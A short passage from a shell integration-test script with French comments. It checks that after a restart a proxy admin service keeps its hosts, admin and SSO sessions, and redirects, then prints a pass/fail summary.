check "redémarrage : sessions admin et SSO conservées, sites servis" '{ [[ $(api GET /api/proxy-hosts) == *open.test.lan* ]]; } && { [[ $(curl -s -b $A $ADMIN/api/auth/status) == *"alice@example.org"* ]]; } && { [[ $(curl -s -o /dev/null -w "%{http_code}" $R http://go.test.lan/) == 302 ]]; }'

echo
echo "Résultat : $PASS réussis, $FAIL échoués"
[[ $FAIL == 0 ]]
